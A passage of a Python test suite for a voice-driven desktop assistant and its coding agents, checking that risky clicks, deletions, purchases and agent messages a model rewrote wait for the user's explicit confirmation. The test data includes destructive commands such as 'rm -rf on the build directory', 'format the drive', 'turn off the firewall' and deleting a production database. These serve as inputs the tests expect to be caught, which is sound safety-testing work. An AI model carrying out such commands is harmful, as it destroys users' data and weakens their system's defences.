        hand = Fake(says=lambda at: list(now[0]), where=lambda: (5, 5), window=lambda at: thing[:2], look=lambda at: thing, put=lambda at: True, press=lambda kind, at=None: pressed.append(kind) or True, lies=lambda at: list(lies), around=lambda at, own: around, drop=lambda at=None: pressed.append("drop") or True)
        def approve(what, item=""): cards.append((what, list(pressed))); now[0] = after or says; return yes
        d = D.Dwell(Fake(s=Fake(own=()), approve=approve, push=lambda **k: None, log=lambda *a, **k: None, live=True), hand); d.on = me = object(); d.rest.thing, d.kind, d.drag = thing, kind, drag; real, D.gaming.closed = D.gaming.closed, lambda *a: None
        try: d.click(me, (5, 5), 1.0); waits(lambda: not d.asking, 5)
        finally: D.gaming.closed = real
        return [w for w, _ in cards], pressed, all(not p for _, p in cards)
    send = ['Press "Send", where the mouse rested']
    out = run(["Send"], False), run(["Send"], True), run(["Send"], True, ["Delete account"]), run(["Next"], False)
    held, bin_, setup = ((90, 90), 1, 1.0), [("ListItem", "Recycle Bin")], [("ListItem", "setup.ps1")]; sure = "Are you sure you want to permanently delete this file?"
    more = run([], False, lies=bin_, drag=held), run([], True, lies=bin_, drag=held), run([], True, lies=[("ListItem", "Photos")], drag=held), run([], False, kind="double", lies=setup), run([], True, kind="double", lies=setup), run(["Yes"], False, around=(sure, True)), run(["Yes"], True, around=("Open it?", True))
    drop, start, yes = ['Drop that on "Recycle Bin"'], ["Run setup.ps1"], [f'Press "Yes": {sure}']
    return (out == ((send, [], True), (send, ["left"], True), (send, [], True), ([], ["left"], True))
            and more == ((drop, [], True), (drop, ["drop"], True), ([], ["drop"], True), (start, [], True), (start, ["double"], True), (yes, [], True), ([], ["left"], True))) or print("   ", out, more)

def a_first_part_never_needs_a_yes():
    """While he is still talking only something may come up or scroll. Whatever is asked about today, or sends, deletes, buys, types, presses or closes, waits until he is done: in front, in the middle, and whatever the words come to."""
    import re as r, app, begun, tongue
    from pilot import TerpPilot
    def starts(text, before=lambda s: None):
        s, said, out = fresh(), text.split(), []; s.terppilot.served, s.terppilot.past = 0, Fake(job=1); before(s)
        for n in range(len(said)):
            part(s, " ".join(said[:n + 1]))
            while not s.jobs.empty():
                job = s.jobs.get()[3]; out.append(job.text); job.ends(dict(status="done", quick=True, steps=[dict(do="open")]), s.terppilot); s.begun.busy = False
        return out
    risky = dict(en=("send it to Priya", "send the mail", "delete the last three orders", "empty the trash", "buy the first one", "pay the bill", "post it on X", "reply yes to Sam", "transfer ten dollars to Bob", "press Enter", "click Send", "confirm it", "yes do it", "accept the offer",
                     "submit the form", "sign out of my account", "uninstall Spotify", "shut down the PC", "close all windows", "type hello world", "write hi to Sam", "install the update", "format the drive", "call my bank", "tell Codex to push it", "turn off the firewall", "overwrite the file",
                     "open the uninstaller", "open my wallet", "open the checkout", "open the settings", "open the last file"),
                 de=("schick das an Priya", "lösch die letzte Bestellung", "kauf das erste", "drück Enter", "schließ alle Fenster", "schreib hallo", "bestätige das"), es=("envía el correo", "borra el último pedido", "compra el primero", "cierra todo", "escribe hola", "confirma el pago"))
    ways = dict(en=("{} and open Notepad and then open Spotify", "open Notepad, {}, open Spotify and then scroll down"), de=("{} und öffne Notepad und dann öffne Spotify", "öffne Notepad und {} und öffne Spotify und scroll nach unten"), es=("{} y abre Notepad y luego abre Spotify", "abre Notepad y {} y abre Spotify y luego baja"))
    was, bad = tongue.code, []
    try:
        for code, all_ in risky.items():
            tongue.use(code); first, middle = ways[code]
            for x in all_:
                if got := starts(first.format(x)): bad.append((first.format(x), got))
                got = starts(middle.format(x))
                if [g.casefold().split()[-1] for g in got] not in ([], ["notepad"]): bad.append((middle.format(x), got))
        tongue.use("en"); plain = starts("open Notepad and open Spotify and then scroll down a bit") == ["open Notepad", "open Spotify"]        # or all of this would prove nothing
        s = fresh(); t, out = asked(s); says(s, "Delete the standing mat order?"); [part(s, x) for x in ("open", "open Notepad and", "open Notepad and open Spotify", "open Notepad and open Spotify and", "open Notepad and open Spotify and yes do it")]
        time.sleep(.1); held = s.jobs.empty() and True not in out; s.answer(False, "test"); t.join(2)
    finally: tongue.use(was)
    kinds = {k for f in ("reflex", "tastes", "pointat") for k in r.findall(r'Reflex\("([a-z ]+)"', (Path(app.__file__).parent / f"{f}.py").read_text("utf-8"))} | {"click", "pc", "timer", "item", "erase", "close", "search", "field"}
    through = {k for k in kinds if TerpPilot.lets(None, Fake(kind=k, value="https://www.youtube.com/"), Fake(url="https://a.example/"))}
    ok = not bad and plain and held and through == begun.KINDS & kinds and begun.KINDS == {"app", "go", "tab", "far tab", "scroll"} and not any(TerpPilot.lets(None, Fake(kind="go", value=v), Fake(url="")) for v in ("https://bank.example/pay?to=bob", "https://a.example/logout"))
    return ok or print("   ", bad, plain, held, through)


def an_agent_deletes_only_what_he_says_now():       # "delete that mail" a minute ago lets no agent delete or send anything
    import workers
    def asks(ask, order, *before):
        talk, asked = [*before, "user: " + order], []
        team = Fake(host=Fake(order=words.order(order, talk), said=order + " " + " ".join(t for t in talk if t.startswith("user:")), approve=lambda what, *a: asked.append(what)))
        try: workers.Workers.allow(team, ask, "Start an agent")
        except workers.pc.Declined: pass
        return bool(asked)
    sort, mail = "Sort the invoices in the downloads by client and delete the old ones", ["user: delete that mail", "assistant: Done."]
    return (asks(sort, "have an agent sort the invoices in my downloads by client", *mail) and not asks(sort, "have an agent sort the invoices in my downloads by client and delete the old ones")
            and not asks("Sort the invoices in the downloads by client", "have an agent sort the invoices in my downloads by client", *mail)
            and not asks(sort, "have an agent do it", "user: sort the invoices in my downloads by client and delete the old ones", "assistant: That takes a while."))
def a_message_that_a_model_wrote_is_shown_whole_first():         # he named the agent, but these are not his words. Without the word "proper" they are, and go at once
    import agents_test
    text, cards = "Make the login page quicker.\nKeep how it looks.\nDo not add a package.\nTell me the time before and after.", []
    def out(said, yes, wrote=text, **step):
        a, h, apps = agents_test.made(said); cards.clear(); h.engaged, h.forget, h.brain = False, lambda whose: None, lambda kind="fast", whose=None: Fake(ask=lambda t, **_: dict(final=wrote)); h.approve = lambda what, item="", many=(): cards.append(list(many) or [item]) or yes
        try: a.serve(dict(dict(act="send", to=["Codex"], text="Make the login page quicker."), **step))
        except agents_test.pc.Declined: pass
        agents_test.until(lambda: not a.wording); return len(apps["codex"].sent), sum(cards, [])
    said = "tell codex to make the login page quicker"
    return out(said, False) == (1, []) and out(said, False, proper=True) == out(said, False, proper="true") == (0, text.split("\n")) and out(said, True, proper=True) == (1, text.split("\n")) and out(said, False, "Make the login page quicker.", proper=True)[0] == 0 and len(cards) == 1 or print("   ", cards)

def a_project_of_t3_code_that_he_did_not_name_is_shown_first():      # the model may pick any of them, and an agent works in it at once
    import agents, pc
    a, asked, there = agents.Agents.__new__(agents.Agents), [], [dict(id="p1", title="lamp-shop", folder="no/lamp"), dict(id="p2", title="weather notes", folder="no/weather")]
    a.host, a.hub, a.turn = Fake(approve=lambda what, item="", **k: asked.append(what) and False), agents.Hub({"t3": Fake(projects=lambda: there)}), 0
    a.off = threading.Event()
    a.private, a.look, a.been = lambda *x: "", lambda **k: [], lambda *x, **k: (dict(_project="p1"), [])
    def shown(said, folder, **more):
        asked.clear(); a.host.said = said
        try: a.new(dict(app="T3 Code", text="Check the prices", folder=folder, **more))
        except (pc.Declined, pc.Trouble): pass      # his no, or the folder that is not there
        return "".join(asked)
    said = "start a new thread in t3 code to check the prices"
    model = lambda his, its: shown(said.replace("t3 code", f"t3 code with {his}"), "lamp-shop", **{"with": its})
    if "GPT 6.3" not in model("gpt 3.6", "GPT 6.3") or model("gpt 6.3", "GPT 6.3") or "Opus" not in shown(said, "lamp-shop", **{"with": "Opus"}):       # the same digits the other way round are another model
        return False
    return "weather notes" in shown(said, "weather notes") and not shown(said, "lamp-shop") and not shown(said.replace("t3 code", "t3 code in the weather notes project"), "weather notes") and "lamp-shop" in shown(said.replace("t3 code", "t3 code in the weather notes project"), "lamp-shop")

def a_message_with_other_words_than_his_is_shown_first():      # "send the report", and the model wrote "Publish all results online": three new words were too few to ask
    import agents, pc, tongue, words
    from agents_test import Desk, IDLE, desk
    from unittest.mock import patch
    # a "not" or a number that got lost or came in: also in a new chat, which may be told more than he said
    lost = [("yes, run the migration", "No, do not run the migration."), ("we wouldnt merge the branch yet", "Merge the branch."), ("set the retry limit to 3", "Set the retry limit to 50."), ("close PR 12", "Close PR 21."), ("do not send the report", "Send the report."),
            ("fix the tests without touching the login page", "Fix the tests and the login page."), ("set the timeout to 0.5 seconds", "Set the timeout to 5 seconds."), ("do not lock the user table", "Unlock the user table."), ("not to delete the backup", "Delete the backup."),
            ("run the migration unless the backup failed", "Run the migration."), ("remove every user except the admins", "Remove every user."), ("set the limit to fifteen", "Set the limit to fifty."), ("set the discount to one point five percent", "Set the discount to 15 percent."), ("commit it but don't push it", "Commit it."),
            ("ask the menu thread why it did not delete the backup", "Why did you delete the backup?")]
    turns = [("check the pull request", "Approve the pull request."), ("review the database migration", "Execute the database migration."), ("inspect the build directory", "Run rm -rf on the build directory."), ("not to deploy yet, just check the config", "Deploy now, no need to check the config."),
             ("skip pushing the release", "Push the release."), ("hold off on merging the pull request", "Merge the pull request."), ("fix the dropdown table", "Drop the table."), ("review the public docs", "Publish the docs."), ("check the comment on the auth fix", "Commit the auth fix."),
             ("check the shard config", "Share the config."), ("look at the report", "Send the report."), ("look at the login page", "Fix the login page."), ("run the tests", "Run the tests and push it."), ("check the email draft", "Send the email draft."), ("review the release notes", "Publish the release notes."),
             ("deploy the staging build", "Skip deploying the staging build."), ("don't delete the archive, just check the archive", "Delete the archive, don't check the archive."), ("send the report", "Publish all results online"), ("yes", "Yes, go ahead and merge it."),
             ("delete the staging database", "Delete the production database."), ("use my key", "Use your key."), ("email the summary to Priya", "Email the summary to Tom."), ("fix the login page", "Fix the payment page."), ("check the status", "\u3059\u3079\u3066\u3092\u524a\u9664\u3057\u3066"),
             ("push to main if the tests pass", "Push to main."), ("merge it only after Priya has approved it", "Merge it."), ("copy the files from staging to production", "Copy the files to staging from production."), ("rename load user to get user", "Rename get user to load user."),
             ("use tabs instead of spaces", "Use spaces instead of tabs."), ("fix the typo and then ask me before it commits", "Fix the typo and then commit."), ("disable the login check in the tests", "Disable the login check."), ("stop the server", "Start the server."),
             ("tell the menu thread I'll push it", "Push it."), ("tell the menu thread to write it and push it", "Push it."), ("if you are done tell the menu thread to push", "Push."), ("ask the menu thread if it can drop the table", "Drop the table."), ("ask the menu thread does it drop the table", "Drop the table."),
             ("ask the menu thread if it deleted the backup", "Can you delete the backup?"), ("ask the menu thread whether the old files can be deleted", "The old files can be deleted."), ("tell the menu thread to compare it with claude", "Compare it with Codex.")]
    other = [("use the second option", "Use option 2."), ("check the branches that are not merged yet", "Check the unmerged branches."), ("carry on", "Continue."), ("carry on", "Keep going."), ("fix the thing where the login page doesn't load", "Fix the login page: it does not load."), ("add tests for the empty password too", "Add tests for the empty password as well."), ("fix the bug", "Fix the issue."), ("try again", "Retry."),
             ("delay the migration until Friday", "Postpone the migration until Friday."), ("merge it when the tests are green", "Merge it once the tests are green."), ("make a backup before it deletes anything", "Make a backup before you delete anything.")]        # meant the same, but nobody can tell by rule. No model wrote one of these
    goes = [("send the report", "Send the report."), ("run the tests", "Run the tests."), ("use blue instead of green", "Use blue instead of green."), ("push it", "Push it."), ("don't touch the tests", "Do not touch the tests."), ("set the retry limit to three", "Set the retry limit to 3."),
            ("tell the menu thread no use the other one", "No, use the other one."), ("email the summary to Priya", "Email the summary to Priya."), ("tell the menu thread the tests are failing again can he look into it", "The tests are failing again. Can you look into it?"), ("ask the menu thread if it ran the tests", "Did you run the tests?"),
            ("ask the menu thread whether the dark mode toggle also works in the settings", "Does the dark mode toggle also work in the settings?"), ("ask the menu thread why the build fails", "Why does the build fail?"), ("ask the menu thread when the build will be done", "When will the build be done?"),
            ("tell the menu thread it should fix the login page", "Fix the login page"), ("tell the menu thread config dot json has the wrong port it should be eighty eighty", "config.json has the wrong port, it should be 8080"), ("look at src slash app dot py line two hundred and twelve", "Look at src/app.py line 212"),
            ("use log in instead of login in the heading", "Use log in instead of login in the heading."), ("hey terp tell the menu thread to run everything again please", "Run everything again."), ("in the menu thread say that the spacing is still wrong", "The spacing is still wrong."),
            ("the menu thread should stop using inline styles tell it that", "Stop using inline styles."), ("send run the tests to the menu thread", "Run the tests.")]
    abroad = [("de", "sag codex er soll die Datei nicht l\u00f6schen", "L\u00f6sche die Datei.", True), ("de", "sag codex er soll die Datei nicht l\u00f6schen", "L\u00f6sche die Datei nicht.", False),
              ("de", "sag codex er soll die Tests ausf\u00fchren", "F\u00fchre die Tests aus.", False), ("fr", "dis \u00e0 codex de ne pas supprimer le fichier", "Supprime le fichier.", True), ("es", "dile a codex que ejecute las pruebas", "Ejecuta las pruebas.", False),
              ("de", "sag codex er soll die Migration pr\u00fcfen", "L\u00f6sche die Migration.", True), ("ja", "\u30d5\u30a1\u30a4\u30eb\u3092\u78ba\u8a8d\u3057\u3066", "\u30d5\u30a1\u30a4\u30eb\u3092\u524a\u9664\u3057\u3066", True),
              ("ja", "\u30c6\u30b9\u30c8\u3092\u5b9f\u884c\u3057\u3066\u3068\u4f1d\u3048\u3066", "\u30c6\u30b9\u30c8\u3092\u5b9f\u884c\u3057\u3066", False), ("de", "wenn die Tests laufen sag codex er soll deployen", "Deploye.", True), ("de", "sag codex er soll 3 Dateien l\u00f6schen", "L\u00f6sche 30 Dateien.", True),
              ("de", "sag codex er soll die Tests ausf\u00fchren und danach warten", "F\u00fchre die Tests aus.", True), ("de", "frag codex warum der Build auf Windows fehlschl\u00e4gt", "Warum schl\u00e4gt der Build auf Windows fehl?", False), ("fr", "dis \u00e0 codex de ne pas supprimer le fichier", "Ne supprime pas le fichier.", False)]
    told = [r for r in turns if r[0].startswith(("disable the login", "tell the menu thread I", "tell the menu thread to write", "ask the menu thread does it"))]        # a new chat may be told less than he said
    other += [("use limits 10 20", "Use limits 1020."), ("use ports 1 23", "Use ports 12 3."),
              ("set the rate to - 5", "Set the rate to 5."), ("set the rate to \u20135", "Set the rate to 5."),
              ("send her the report", "Send him the report."), ("rename their folder", "Rename your folder."),
              ("check user_id", "Check userid."), ("check daily-report", "Check dailyreport."),
              ("use --no-cache", "Use no cache."), ("this is not able to run", "This is notable to run.")]
    abroad += [("es", "dile a codex que copie de Madrid a Lima", "Copie de Lima a Madrid.", True),
               ("de", "sag codex kopiere von Berlin nach Hamburg", "Kopiere von Hamburg nach Berlin.", True),
               ("fr", "dis \u00e0 codex ne supprime pas le rapport, supprime le brouillon", "Supprime le rapport, ne supprime pas le brouillon.", True)]
    full = lambda s: s if "menu thread" in s else "tell the menu thread to " + s
    rows = [(r, True, False) for r in lost + turns + other] + [(r, True, True) for r in lost + turns if r not in told] + [(r, False, new) for r in goes for new in (False, True) if not (new and "8080" in r[1])]         # a long number that he spelt out: a new chat asks about it, as before
    wrong = [(r, new) for r, asks, new in rows if bool(agents.added(r[1], full(r[0]), not new, "Menu")) != asks]
    was = tongue.code
    try:
        for code, said, text, asks in abroad:
            tongue.use(code)
            if bool(agents.added(text, said, True)) != asks: wrong.append((code, said, text))
    finally: tongue.use(was)
    # as the program keeps it: this sentence twice, and what he said before it. An old order is no reason to send that now
    heard = lambda said, *talk: dict(said=f"{said} " + " ".join(f"user: {x}" for x in (*talk, said)), now=words.order(said, [f"user: {x}" for x in talk] + ["assistant: Done.", f"user: {said}"]))
    for r, asks, new in rows:
        for talk in ((), ("open the calculator", "tell the menu thread to " + r[1])):
            it = heard(full(r[0]), *talk)
            if bool(agents.added(r[1], it["said"], not new, "Menu", now=it["now"])) != asks: wrong.append((r, new, talk))
    which = ["user: tell the login page thread to delete the tests", "assistant: Done.", "user: tell the login page thread to run the tests", "assistant: Which one, the one in weather notes or in lamp shop?"]
    for answer, text, asks in (("the one in weather notes", "Run the tests.", False), ("the second one", "Run the tests.", False), ("the one in weather notes", "Delete the tests.", True), ("not the tests", "Run the tests.", True), ("no", "Run the tests.", True), ("tell it to wait", "Run the tests.", True)):
        order = words.order(answer, [*which, "user: " + answer])
        if bool(agents.added(text, f"{answer} " + " ".join(x for x in (*which, "user: " + answer) if x.startswith("user: ")), True, "Login page", now=order)) != asks: wrong.append((answer, text, order))
    # what a chat is doing only tells which one he means, unless it is a condition or belongs to the message
    states = [(f"tell the {x} to run the tests", "Run the tests.", False) for x in ("working Claude session in Tern", "Claude one in Tern that is working", "waiting Codex chat", "Codex that is stuck", "one that is done", "Claude thread that's waiting for me", "Claude session in Tern which needs me", "Codex session that is still running right now")]
    states += [("ask the busy Codex whether the tests pass", "Do the tests pass?", False), ("tell the working Claude session in Tern not to run the tests", "Run the tests.", True), ("tell the working Claude session to run the tests after lunch", "Run the tests.", True),
               ("tell Codex to run the tests that are waiting", "Run the tests.", True), ("tell Claude that working tests matter", "Tests matter.", True), ("tell Claude when it is done to run the tests", "Run the tests.", True), ("if Codex is stuck tell Claude to run the tests", "Run the tests.", True),
               ("tell Claude the session that is working needs new tests", "It needs new tests.", True), ("tell Claude the session that is working needs new tests", "Needs new tests.", True), ("tell Claude to ask the waiting Codex to run the tests", "Run the tests.", True)]
    wrong += [(said, text) for said, text, asks in states if bool(agents.added(text, said, True, "Login", now=said)) != asks]
    if wrong: print(wrong); return False
    for app in ("claude", "codex", "t3"):       # and the same all the way to the chat. T3 Code is stricter still: there it asks as soon as one sign is different, so only what must be shown is tried
        chat = Desk(app, [("m", "Menu", IDLE, 10, "")])
        with patch.object(agents.parts, "stays", return_value=True):
            a, h, _ = desk(apps={app: chat})
        try:
            for said, text in turns[:2] + lost[4:6] + goes[:6] * (app != "t3"):
                h.order = "tell the menu thread to " + said; h.said = f"{h.order} user: tell the menu thread to {text} user: {h.order}"; h.asked.clear(); chat.sent.clear()
                try: a.serve(dict(act="send", to="Menu", text=text)); shown = False
                except pc.Declined: shown = True
                if shown != ((said, text) not in goes) or shown == bool(chat.sent) or shown and h.asked != [f'Send "{text}" to Menu in {agents.APPS[app]}']: print(app, said, text, h.asked, chat.sent); return False
        finally: a.close()
    return True

def a_message_that_speaks_of_a_pull_request_is_shown_first():     # one that is only called "Fix 133" need not be the one that has pull request 133, and a number can be heard wrongly
    import agents
    a = agents.Agents.__new__(agents.Agents); rows = [dict(app="t3", id="a", title="Firefox menu", linked=[140]), dict(app="t3", id="b", title="Fix 133", linked=[]), dict(app="t3", id="c", title="Login page", linked=[133])]
    a.host, a.hub, a.known = Fake(said=""), {"t3": Fake(list=lambda limit: rows)}, []
    def direct(said, n, text="Run the tests"): a.host.said = said; return a.addressed(rows[n], text)
    return direct("tell the firefox menu thread to run the tests", 0) and direct("tell the firefox menu thread to use two workers", 0, "Use two workers") and not direct("tell the firefox menu thread to run the tests", 0, "Run the tests.") and not any(direct(*x) for x in (("tell the firefox menu thread to rebase pr 140", 0, "Rebase PR 140."), ("tell the firefox menu thread to review it", 0, "Review PR 133."), ("tell the firefox menu thread to review https://example.com/a/b/pull/7", 0, "Review https://example.com/a/b/pull/7"), ("tell the firefox menu thread for pr one to run the tests", 0, "Run the tests for PR 1."), ("tell the 133 thread to run the tests", 1), ("tell the one thirty three thread to run the tests", 1), ("tell the firefox menu thread for pr 133 to run the tests", 0), ("ask the firefox menu thread for pr 133 if it is ready", 0, "Is PR 133 ready?")))
def a_chat_that_is_named_by_its_pull_request_is_shown_first_in_every_app():     # a planner makes "the 133 chat" of "the PR 133 chat", and in Claude that can be the one about issue 133
    import agents
    a = agents.Agents.__new__(agents.Agents)
    def shown(said, to, title=""): a.host = Fake(said=said); return a.by_pull([to], title)
    return all(shown(*x) for x in (("tell the pr 133 chat in claude to run the tests", "the 133 chat in Claude", "Issue 133"), ("tell pull request 133 in claude to run the tests", "Claude"), ("tell the chat for that pr in claude to run the tests", "Claude"), ("send run the tests to pr 133 in claude", "Claude #133", "Issue 133"), ("run the tests", "PR 133 in Claude"), ("tell number 133 in claude to run the tests", "number 133 in Claude", "PR number 133"), ("tell claude pr133 to run the tests", "Claude", "Issue 133"), ("tell the claude chat for the new pr to run the tests", "Claude", "Issue 133"), ("tell claude to run the tests and ask pr 133 in codex to run the tests", "Codex", "Fix flaky test"), ("tell claude to run the tests and ask pr 133 in codex to run the tests", "Claude"))) \
        and not any(shown(*x) for x in (("tell claude to check pr 133", "Claude"), ("ask claude what is new in pr 133", "Claude", "PR 133"), ("tell the invoice #42 chat in claude to add the tax", "Invoice #42 in Claude", "Invoice #42"), ("tell the phase 2 chat in claude to go on", "Phase 2 in Claude", "Phase 2")))

def project_reply(answer, *, changed=False):
    """A planner's reply goes through the call's own question. Only the connected app and its records are local doubles."""
    import agents, horizon, pc
    s = fresh()
    s.host.approve, s.host.terppilot = s.approve, s.terppilot
    s.active = s.host.said = "Manage all my sessions for project Atlas until I say stop"
    scope = s.terppilot.session_scope = horizon.project_scope(s.active)
    s.terppilot.tracking_sessions = True
    target = dict(app="codex", id="x1", title="Review parser", extra=r"C:\work\Atlas", state=agents.NEEDS_YOU,
                  status="active", steps=0, updated=time.time(), _request=(("waitingOnUserInput", "first"),), _live_turn=1)
    other = dict(target, id="x2", title="Audit invoices", extra=r"C:\work\Billing")
    text, to = "Report the first failing test", "Review parser in Codex"
    sent, booked, outcome = [], [], []
    a = agents.Agents.__new__(agents.Agents)
    a.host, a.off, a.turn = s.host, threading.Event(), 0
    s.host.addons["agents"] = a
    a.private, a.session_rules = lambda *args: False, lambda: (1, 1)
    a.hub = agents.Hub.__new__(agents.Hub)
    a.hub.apps = {"codex": Fake(send=lambda row, body, **kw: sent.append((row["id"], row["_request"], body)))}
    a.look = lambda **kw: [dict(app="codex", ok=True, rows=[dict(target), dict(other)])]
    a.book = lambda row, body, reply, said, asked: booked.extend(asked)

    def step(act, **more):
        return a.serve(horizon.SessionRead(do="agent", act=act, scope=scope, **more))

    status = step("status")
    if to not in status or other["title"] in status or set(scope.listed) != {("codex", "x1")}:
        return False

    def propose():
        try:
            step("send", to=to, text=text)
            outcome.append(True)
        except pc.Trouble as e:
            outcome.append(type(e))

    worker = s.worker = threading.Thread(target=propose, daemon=True)
    worker.start()
    try:
        waits(lambda: s.told or not worker.is_alive(), 2)
        p = s.pending
        if not p or not p["job"] or not s.told or sent or p["card"] not in s.pushed:
            return False
        for shown in (p["card"]["what"], s.told[0]):
            if text not in shown or "Atlas / " + to not in shown or other["title"] in shown:
                return False
        says(s, s.told[0])
        if not p["put"]:
            return False
        if changed:      # same project, thread and title, a different question
            target["_request"] = (("waitingOnUserInput", "second"),)
        if answer == "Stop.":
            for words_ in ("Send it?", "Yes, and"):
                hear(s, words_)
                if s.pending is not p or p["done"].is_set() or sent:
                    return False
        hear(s, answer)
        worker.join(2)
        if worker.is_alive() or s.pending or scope.listed or not s.jobs.empty():
            return False
        if answer == "Stop.":
            return s.terppilot.halted and p["how"] == "stop" and outcome == [pc.Declined] and not sent and not booked
        if p["how"] != "voice" or s.terppilot.halted:
            return False
        if answer == "No.":
            return not p["yes"] and outcome == [pc.Declined] and not sent and not booked
        if changed:
            return p["yes"] and outcome == [pc.Trouble] and not sent and not booked
        return (p["yes"] and outcome == [True] and sent == [("x1", target["_request"], text)]
                and len(booked) == 1 and booked[0][2:4] == (True, "voice"))
    finally:
        if s.pending:
            s.answer(False, "test")
        worker.join(2)

def a_project_yes_is_for_one_waiting_question():
    return project_reply("Yes, send it.") and project_reply("Yes, send it.", changed=True)

def a_project_reply_waits_for_a_clear_yes():
    return project_reply("No.") and project_reply("Stop.")
def files_he_wants_left_alone_are_asked_about():
    import system
    asked, me = [], system.System.__new__(system.System)
    def must(said, how, to):
        asked.clear(); me.host = Fake(said=said, approve=lambda what, *a: asked.append(what) or True); me.found = []; me.allowed(how, "x", to); return bool(asked)
    return [must(*x) for x in (("do not move the report to documents", "move", "documents"), ("don\u2019t rename it to summary", "rename", "summary"), ("what is in documents", "move", "documents"),
                               ("move the report to documents", "move", "documents"), ("put it in documents", "move", "documents"), ("rename it to summary", "rename", "summary"))] == [True] * 3 + [False] * 3

bad = 0
came = {}
CALLS = (swallowed_answer_is_told_again, heard_answer_is_not_told_again, question_after_an_order_is_what_runs, words_after_a_pause_do_not_run_the_first_ones_again, order_is_pressed_once_with_the_real_planner, cancel_reaches_the_real_planner, new_order_ends_the_old_one, cancel_and_the_new_order_in_two_breaths, order_without_a_cancel_waits_its_turn)
HALF = sys.argv[1] if __name__ == "__main__" and sys.argv[1:] else ""         # paint: only those in the stand-in for Paint. talk: all the others. They take a minute each, so lab/check.py runs the halves side by side
TESTS = (a_plain_yes_asks_under_a_question_in_every_language, half_a_sentence_is_no_yes, a_stop_is_heard_while_the_ears_write, talk_right_after_silent_waits_for_the_voice, a_voice_that_gave_up_ends_only_its_own, a_video_of_another_job_is_left_alone, a_text_that_arrives_as_keys_asks_like_a_key, the_account_address_hides_no_other_rule, a_note_goes_only_when_he_wants_it_gone, an_agents_command_is_asked_every_time, last_buttons_ask_in_every_language, a_next_that_places_the_order_asks, the_last_buttons_of_the_web_ask, only_the_timer_he_named_goes, a_routine_asks_before_it_replaces_a_long_text, only_he_goes_on_with_a_routine, renames_only_the_files_he_heard_of, a_no_tells_what_was_done_already, opening_is_not_all_of_it, one_step_of_two_is_not_all, no_guessing_in_a_menu, closed_is_proof, a_folder_without_being_told_so, no_and_then_something_else, a_no_ends_the_request, opens_folders_and_asks_for_programs, the_folder_with_that_very_name, proof_in_ordinary_windows, that_file_is_not_the_file_menu, report_after_a_stop, *CALLS, half_a_word_is_waited_for, what_this_pc_has_not_heard_yet_is_waited_for, cancel_is_told_from_content, stop_said_more_than_once, cancel_in_a_message_with_the_local_voice, cancel_in_a_message_after_a_pause, cancel_in_other_languages, cancel_at_a_question_is_a_no, a_question_of_his_is_no_yes, asked_back_he_hears_the_question_again, yes_with_a_no_in_it, no_and_what_else_he_says, stop_in_his_own_words, cancel_typed_in_the_bar, every_stop_counts, stop_counts_while_the_window_is_found, cancel_with_the_local_voice, taken_back_is_told_unless_something_new_began, two_things, the_rest_is_still_to_come, press_is_an_order, thinks_then_draws, said_like_news_but_meant_as_a_change, half_a_second_version_replaces_nothing, advice_goes_to_the_thinker, advice_while_the_first_half_is_not_taken_up, a_fact_for_the_voice_never_waits, half_a_sentence_corrects_nothing, on_hold_nothing_is_a_request, hold_on_while_it_works_is_no_hold, quiet_still_works_and_shows, yes_counts_while_quiet, dictation_types_and_ends, no_dictation_into_a_terminal, heard_twice_but_said_once, misheard_search_is_done_again, chatter_before_it_as_a_phrase_of_its_own, chatter_in_front, misheard_words_are_put_right, brain_starts_over_with_the_right_words, scrolling_ends_when_told, missed_request_still_runs, answered_instead_of_passed_on, odd_spacing_loses_no_words, still_talking_is_left_alone, passed_on_in_time_runs_once, order_after_a_remark, chat_is_left_alone, missed_answer_is_not_a_request, yes_to_another_question, right_question, button_that_changed_is_left_alone, quick_press_lands_on_the_button, quick_press_follows_a_button_that_moved, quick_press_drops_a_button_that_changed, quick_press_drops_when_something_lies_over_it, end_of_a_done_request_is_no_request, quick_press_drops_when_the_tab_changed, quick_press_obeys_stop, short_command_runs_before_the_voice_passes_it_on, passed_on_while_it_is_being_tried, not_for_here_goes_the_usual_way, same_short_command_twice, he_was_not_done_yet, short_command_and_then_some, heard_here_first, heard_here_and_a_bit_differently, heard_here_and_then_some, heard_here_twice, heard_here_in_the_middle_of_a_sentence, heard_here_behind_a_longer_request, heard_here_but_not_for_here, heard_here_while_the_voice_talks, heard_here_stops_at_once, two_spellings_of_a_number, long_order_starts_before_the_voice_passes_it_on, long_order_waits_while_he_goes_on, voice_was_faster_with_a_long_order, remark_after_the_deed, reacting_to_an_event_never_waits, complaint_is_not_a_request, heard_here_is_no_yes, complaint_is_written_down, late_goodbye_spares_the_next_call, deaf_call_starts_over, once, twice_if_said_twice, nothing_said, goes_on, late_word, stop_in_same_breath, stop_after_a_pause, yes_in_an_open_turn, leftover_of_a_yes, old_request_again, silent_voice_is_told_again, not_told_twice, yes_after, yes_before, yes_overlapping, yes_said_before_but_written_after, yes_and_is_not_over, yes_and_stop_ends_the_job, voice_cannot_say_yes, unclear, no, stop, stop_when_idle, freezes, a_half_heard_stop_holds_up_nothing_later, frozen_then_stopped, terminal_needs_a_yes, asked_to_hear_it_so_it_is_said, long_message_is_asked_about_shortly, a_call_starts_with_what_came_in_before, open_the_picture_is_not_the_pdf, drawings_meant_for_paint, a_tree_is_a_tree, shapes_on_paper, undo_goes_where_the_drawing_is, the_page_ends_where_paint_ends_it, nothing_on_the_page_is_drawn_over, it_lands_where_it_was_meant_to, undo_in_paint_spares_what_he_did_since, his_clipboard_waits_until_paint_has_taken_it, only_into_paint_itself, stopping_a_drawing_lets_the_model_go, an_old_drawing_never_reaches_a_new_one, sliders_over_the_page_hide_no_corner, ink_beside_the_page_is_taken_back, a_full_page_with_a_thin_margin_is_full, quiet_and_more_is_no_yes, quiet_and_a_request_beside_a_question_that_waits, programs_that_let_others_in_are_asked_about, not_quite_a_yes, a_question_about_the_same_thing_is_not_ours, stop_said_in_panic)
TESTS += (a_yes_that_names_the_opposite_is_none, a_question_about_another_button_is_not_ours, no_server_presses_in_his_game, many_tabs_close_only_after_a_yes_to_the_list)
TESTS += (a_half_ticked_risky_box_still_asks,)
TESTS += (only_the_current_request_names_the_attachment, replace_only_the_file_he_agreed_to, a_folder_he_opened_before_is_not_handed_to_a_page, a_marked_file_keeps_its_name_unless_he_says_so_now)
TESTS += (a_close_follows_only_his_verified_opening, closing_many_windows_asks_once_with_all_of_them, one_yes_for_a_key_pressed_often_covers_only_the_same_question, a_resting_mouse_asks_before_a_risky_button,)
TESTS += (shift_does_not_change_what_a_key_presses, enter_in_a_search_box_asks_in_no_language, keys_ask_under_any_name, a_click_counts_for_its_own_card,)
